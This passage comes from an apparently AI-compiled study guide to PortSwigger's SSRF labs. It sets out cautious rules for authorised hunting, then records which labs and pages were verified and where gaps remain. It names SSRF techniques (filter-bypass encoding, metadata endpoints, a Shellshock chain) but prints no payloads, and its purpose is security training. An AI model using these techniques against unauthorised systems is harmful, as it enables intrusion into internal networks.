  are deliberately vulnerable; a production internal range is not a lab.
- No destructive commands. Never run command-execution payloads (such as
  the Shellshock payload in Test case 6) against real systems. The
  Shellshock lab exists to teach the chain on a sacrificial host; in a
  hunt, stop at proving the blind fetch and the internal reach, and
  report the exposure without executing commands.
- No destructive admin actions. The labs delete a user to prove admin
  reach; on a real target, never invoke delete/modify/state-changing
  admin endpoints. Prove reachability against a harmless, read-only
  endpoint (e.g. an admin login page or status page that reveals no
  sensitive data) and stop there.
- No pivoting into sensitive internal services beyond reachability.
  Demonstrate that the fetcher can reach an internal address/port with a
  benign request; do not browse internal admin panels, read internal
  data, extract credentials, or chain into further internal systems.
  Keep sweeps narrow, slow, and within the authorized range; a /24 sweep
  at lab speed can be abusive on a production network — throttle, and
  prefer targeted probes when the range is unknown.
- OOB only via own infrastructure. Use only your own Collaborator,
  interactsh, or self-hosted listener domains for out-of-band detection.
  Never point a target's fetcher at third-party systems, and never use
  another researcher's callback domain. Use unique subdomains per probe
  so callbacks are attributable and no other tester's traffic is mixed
  in.
- No file writes outside own test objects. SSRF probes must not write
  files, create records, or mutate state on the target or on internal
  systems. If a fetch could trigger a state-changing internal action,
  do not send it.
- Do not exfiltrate real data. If a probe unexpectedly returns sensitive
  internal content, stop, preserve only the minimum evidence needed to
  report (redacted), and do not request more. Do not forward internal
  data to external systems.
- Mind egress and third-party harm. The Academy itself firewalls labs
  away from arbitrary external systems; apply the same discipline in
  reverse — never use a target's SSRF to attack, scan, or spam third
  parties, and never use it to fetch attacker-controlled exploit content
  into the target's network.
- Record blocks honestly. A blocked probe is evidence of a filter, not
  evidence of safety; equally, a bypass that only works against a lab's
  custom filter must be re-proven, not assumed, on a real target.

## Coverage — labs enumerated (count), pages fetched, gaps (record load failures, do NOT invent content).

- Labs enumerated: 7 of 7 expected labs verified against official pages.
  No newer SSRF lab was found; no expected lab was found removed or
  renamed. Levels: Apprentice ×2 (local server, another back-end
  system), Practitioner ×3 (blacklist filter, open-redirection bypass,
  blind out-of-band detection), Expert ×2 (blind Shellshock, whitelist
  filter). The learning-path page lists the first five labs with these
  levels; the two Expert labs are verified via their own official lab
  pages (whitelist level badge "EXPERT" observed in the official-page
  search result; Shellshock level corroborated as Expert by multiple
  listings — see gap note below).
- Pages fetched in full (browser.open, 2026-11-14): the SSRF topic page
  (all sections: what SSRF is, impact, attacks against the server and
  other back-end systems, circumventing defenses, blind SSRF, partial
  URLs, URLs in data formats, Referer header), the blind-SSRF sub-page,
  the SSRF learning-path page, and the all-labs index (rendered empty
  without JavaScript — enumeration was verified via the learning-path
  page and individual lab pages instead).
- Load failure recorded: direct browser.open fetches of the six
  individual lab pages returned HTTP 429 (rate limit) in one parallel
  batch and were not retried. Lab objectives, levels, and solution steps
  in this file were instead verified from the official lab pages'
  search-result content (crawled 2–8 days before the read date), which
  quotes the objectives and solution steps. No lab was accessed and no
  content was invented to fill the gap.
- Gap — whitelist lab steps 4–5: the available official solution text is
  truncated mid-sentence at the `#` / `%2523` probing steps. The probe
  logic and the final payload are verified; the exact official wording
  of steps 4–5 is not recorded here.
- Gap — Shellshock lab middle steps: the official solution text
  available is truncated between the Collaborator Everywhere install
  step, the Intruder step, the payload-construction step, and the sweep
  step. The User-Agent delivery of the Shellshock payload and the
  Referer-driven sweep are corroborated by multiple independent
  walkthroughs and are consistent with the official fragments; the exact
  official wording of the intervening steps is not recorded here. The
  Shellshock level badge was not directly observed on a fetched official
  page; "Expert" follows the task brief and corroborating listings.
- Gap — open-redirection lab URL: no official-page search result
  surfaced this lab's URL in this pass; the URL listed in Sources is the
  one cited consistently across lab writeups. The lab's objective and
  solution steps are verified from the official solution text quoted in
  search results.
- "SSRF via DNS rebinding" lab: NOT verified. One third-party mapping
  lists it as an Expert lab, but no official PortSwigger lab page for it
  was found, and another writeup explicitly notes DNS rebinding is not a
  standalone Academy lab. It is not counted among the 7 and no
  rebinding test case is included.
- Not covered on the fetched PortSwigger SSRF pages (recorded, not
  invented): hexadecimal IP forms, `0.0.0.0`, IPv6 loopback, cloud
  metadata endpoints (`169.254.169.254`), non-HTTP schemes (gopher/file),
  DNS rebinding/TOCTOU, and timing-based SSRF detection. The time-delay
  probe in Detection probes is marked with its provenance accordingly.
  A hunter needing those lanes should consult another reputable source;
  they are outside what this distillation can attest from PortSwigger's
  SSRF topic.
- No PortSwigger account was created; no lab was launched, attempted,
  solved, or submitted.
